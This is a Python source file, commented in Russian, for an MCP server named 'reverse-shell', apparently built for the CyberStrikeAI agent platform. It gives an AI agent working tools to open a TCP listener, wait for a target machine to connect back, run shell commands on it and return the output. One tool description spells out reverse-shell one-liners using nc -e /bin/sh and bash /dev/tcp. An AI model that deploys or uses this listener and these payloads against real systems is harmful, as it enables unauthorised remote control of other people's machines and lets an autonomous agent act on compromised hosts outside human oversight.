#!/usr/bin/env python3
"""
Reverse Shell MCP Server - сервер обратного шелла через MCP

Через MCP-протокол выставлены возможности обратного шелла: старт и стоп слушателя, выполнение команд у подключённого клиента.
Правки бэкенда CyberStrikeAI не нужны: добавляется как внешний MCP в stdio-режиме.

Зависимости: pip install mcp (или взять venv проекта)
Запуск: python server.py  или  python3 server.py
"""

from __future__ import annotations

import asyncio
import socket
import threading
import time
from typing import Any

from mcp.server.fastmcp import FastMCP

# ---------------------------------------------------------------------------
# Состояние обратного шелла (синглтон: один слушатель, один подключённый клиент)
# ---------------------------------------------------------------------------

_LISTENER: socket.socket | None = None
_LISTENER_THREAD: threading.Thread | None = None
_LISTENER_PORT: int | None = None
_CLIENT_SOCK: socket.socket | None = None
_CLIENT_ADDR: tuple[str, int] | None = None
_LOCK = threading.Lock()
_STOP_EVENT = threading.Event()
_READY_EVENT = threading.Event()
_LAST_LISTEN_ERROR: str | None = None
_LISTENER_THREAD_JOIN_TIMEOUT = 1.0
_START_READY_TIMEOUT = 1.5

# Маркер конца вывода для send_command (чтобы не ждать бесконечно)
_END_MARKER = "__RS_DONE__"
_RECV_TIMEOUT = 30.0
_RECV_CHUNK = 4096


def _get_local_ips() -> list[str]:
    """Список локальных IP (для обратной связи цели) — приоритет у адресов не 127."""
    ips: list[str] = []
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        ip = s.getsockname()[0]
        s.close()
        if ip and ip != "127.0.0.1":
            ips.append(ip)
    except OSError:
        pass
    if not ips:
        try:
            ip = socket.gethostbyname(socket.gethostname())
            if ip:
                ips.append(ip)
        except OSError:
            pass
    if not ips:
        ips.append("127.0.0.1")
    return ips


def _accept_loop(port: int) -> None:
    """В фоновом потоке: bind, listen, accept — принимаем только одного клиента."""
    global _LISTENER, _CLIENT_SOCK, _CLIENT_ADDR, _LISTENER_PORT, _LAST_LISTEN_ERROR
    sock: socket.socket | None = None
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        sock.bind(("0.0.0.0", port))
        sock.listen(1)
        # Чтобы accept() не висел после stop_listener: опрос события остановки с таймаутом
        sock.settimeout(0.5)
        with _LOCK:
            _LISTENER = sock
            _LISTENER_PORT = port
            _LAST_LISTEN_ERROR = None
            _READY_EVENT.set()
        # Цикл accept: принимаем одно соединение или ждём события остановки
        while not _STOP_EVENT.is_set():
            try:
                client, addr = sock.accept()
            except socket.timeout:
                continue
            except OSError:
                break
            with _LOCK:
                _CLIENT_SOCK = client
                _CLIENT_ADDR = (addr[0], addr[1])
            break
    except OSError as e:
        with _LOCK:
            _LAST_LISTEN_ERROR = str(e)
            _READY_EVENT.set()
    finally:
        with _LOCK:
            _LISTENER = None
            _LISTENER_PORT = None
        if sock is not None:
            try:
                sock.close()
            except OSError:
                pass


def _start_listener(port: int) -> str:
    global _LISTENER_THREAD, _LISTENER_PORT, _CLIENT_SOCK, _CLIENT_ADDR, _LAST_LISTEN_ERROR
    old_thread: threading.Thread | None = None
    with _LOCK:
        if _LISTENER is not None:
            # _LISTENER_PORT может кратко стать None (например, сразу после stop/start) — подстраховка в выводе
            show_port = _LISTENER_PORT if _LISTENER_PORT is not None else port
            return f"Уже слушаем (порт: {show_port}) — сначала stop_listener, потом start."
        if _CLIENT_SOCK is not None:
            try:
                _CLIENT_SOCK.close()
            except OSError:
                pass
            _CLIENT_SOCK = None
            _CLIENT_ADDR = None
        old_thread = _LISTENER_THREAD

    # Если старый поток ещё не вышел — ждём немного, чтобы снизить шанс занятого порта
    if old_thread is not None and old_thread.is_alive():
        old_thread.join(timeout=0.5)

    _STOP_EVENT.clear()
    _READY_EVENT.clear()
    _LAST_LISTEN_ERROR = None
    th = threading.Thread(target=_accept_loop, args=(port,), daemon=True)
    th.start()
    _LISTENER_THREAD = th

    # Ждём, пока фоновый поток закончит bind/listen (или упадёт)
    _READY_EVENT.wait(timeout=_START_READY_TIMEOUT)
    with _LOCK:
        err = _LAST_LISTEN_ERROR
        listening = _LISTENER is not None

    if listening:
        ips = _get_local_ips()
        addrs = ", ".join(f"{ip}:{port}" for ip in ips)
        return (
            f"Слушаю на 0.0.0.0:{port}."
            f"Цель подключается на: {addrs} (любой из них). После соединения выполняй команды через reverse_shell_send_command."
        )

    if err:
        return f"Не удалось начать слушать (0.0.0.0:{port}): {err}"

    # Всё ещё не готово: возможно, поток проседает или среда кривая — даём actionable-подсказку
    return f"Запуск слушателя не подтверждён (0.0.0.0:{port}). Проверь reverse_shell_status или повтори позже."


def _stop_listener() -> str:
    global _LISTENER, _LISTENER_THREAD, _CLIENT_SOCK, _CLIENT_ADDR, _LISTENER_PORT
    listener_sock: socket.socket | None = None
    client_sock: socket.socket | None = None
    old_thread: threading.Thread | None = None
    with _LOCK:
        _STOP_EVENT.set()
        _READY_EVENT.set()
        listener_sock = _LISTENER
        old_thread = _LISTENER_THREAD
        _LISTENER = None
        _LISTENER_PORT = None
        client_sock = _CLIENT_SOCK
        _CLIENT_SOCK = None
        _CLIENT_ADDR = None

    if listener_sock is not None:
        try:
            listener_sock.close()
        except OSError:
            pass
    if client_sock is not None:
        try:
            client_sock.close()
        except OSError:
            pass

    # Ждём выхода потока слушателя, чтобы stop/start не дал «порт None, а мы говорим „слушаем“»
    if old_thread is not None and old_thread.is_alive():
        old_thread.join(timeout=_LISTENER_THREAD_JOIN_TIMEOUT)
    with _LOCK:
        _LISTENER_THREAD = None
    return "Слушатель остановлен, текущий клиент (если был) отключён."


def _disconnect_client() -> str:
    global _CLIENT_SOCK, _CLIENT_ADDR
    with _LOCK:
        if _CLIENT_SOCK is None:
            return "Подключённых клиентов нет."
        try:
            _CLIENT_SOCK.close()
        except OSError:
            pass
        addr = _CLIENT_ADDR
        _CLIENT_SOCK = None
        _CLIENT_ADDR = None
    return f"Клиент {addr} отключён."


def _status() -> dict[str, Any]:
    with _LOCK:
        listening = _LISTENER is not None
        port = _LISTENER_PORT
        connected = _CLIENT_SOCK is not None
        addr = _CLIENT_ADDR
    connect_back = None
    if listening and port is not None:
        ips = _get_local_ips()
        connect_back = [f"{ip}:{port}" for ip in ips]
    return {
        "listening": listening,
        "port": port,
        "connect_back": connect_back,
        "connected": connected,
        "client_address": f"{addr[0]}:{addr[1]}" if addr else None,
    }


def _send_command_blocking(command: str, timeout: float = _RECV_TIMEOUT) -> str:
    """Отправляем команду подключённому клиенту и читаем вывод (с маркером конца)."""
    global _CLIENT_SOCK, _CLIENT_ADDR
    with _LOCK:
        client = _CLIENT_SOCK
    if client is None:
        return "Ошибка: подключённых клиентов нет. Сначала start_listener, дождись подключения цели, потом send_command."
    # Маркер конца — чтобы надёжно обрезать вывод
    wrapped = f"{command.strip()}\necho {_END_MARKER}\n"
    try:
        client.settimeout(timeout)
        client.sendall(wrapped.encode("utf-8", errors="replace"))
        data = b""
        while True:
            try:
                chunk = client.recv(_RECV_CHUNK)
                if not chunk:
                    break
                data += chunk
                if _END_MARKER.encode() in data:
                    break
            except socket.timeout:
                break
        text = data.decode("utf-8", errors="replace")
        if _END_MARKER in text:
            text = text.split(_END_MARKER)[0].strip()
        return text or "(пусто)"
    except (ConnectionResetError, BrokenPipeError, OSError) as e:
        with _LOCK:
            if _CLIENT_SOCK is client:
                _CLIENT_SOCK = None
                _CLIENT_ADDR = None
        return f"Соединение разорвано: {e}"
    except Exception as e:
        return f"Ошибка выполнения: {e}"


# ---------------------------------------------------------------------------
# MCP-сервис и инструменты
# ---------------------------------------------------------------------------

app = FastMCP(
    name="reverse-shell",
    instructions="Reverse Shell MCP: локально поднимает TCP-слушатель, ждёт подключения цели и выполняет команды инструментом.",
)


@app.tool(
    description="Поднять слушатель обратного шелла на указанном порту. Цель должна выполнить обратное соединение (например, nc -e /bin/sh YOUR_IP PORT или bash -i >& /dev/tcp/YOUR_IP/PORT 0>&1). Один слушатель и один клиент.",
)
def reverse_shell_start_listener(port: int) -> str:
    """Start reverse shell listener on the given port (e.g. 4444)."""
    if port < 1 or port > 65535:
        return "Порт должен быть в диапазоне 1-65535."
    return _start_listener(port)


@app.tool(
    description="Остановить слушатель обратного шелла и отключить текущего клиента.",
)
def reverse_shell_stop_listener() -> str:
    """Stop the listener and disconnect the current client."""
    return _stop_listener()


@app.tool(
    description="Текущее состояние: слушает ли, порт, подключён ли клиент и его адрес.",
)
def reverse_shell_status() -> str:
    """Get listener and client connection status."""
    s = _status()
    lines = [
        f"Слушает: {s['listening']}",
        f"Порт: {s['port']}",
        f"Адрес подключения цели: {', '.join(s['connect_back']) if s.get('connect_back') else '-'}",
        f"Подключён: {s['connected']}",
        f"Клиент: {s['client_address'] or '-'}",
    ]
    return "\n".join(lines)


@app.tool(
    description="Отправить команду подключённому клиенту обратного шелла и вернуть вывод. Без соединения — сначала start_listener и дождись подключения цели.",
)
async def reverse_shell_send_command(command: str) -> str:
    """Send a command to the connected reverse shell client and return output."""
    # Блокирующий socket I/O выполняем в пуле потоков, чтобы не занять главный поток MCP — status/stop_listener остаются отзывчивыми
    return await asyncio.to_thread(_send_command_blocking, command)


@app.tool(
    description="Отключить только текущего клиента, не останавливая слушатель (можно ждать новое подключение).",
)
def reverse_shell_disconnect() -> str:
    """Disconnect the current client without stopping the listener."""
    return _disconnect_client()


if __name__ == "__main__":
    app.run(transport="stdio")
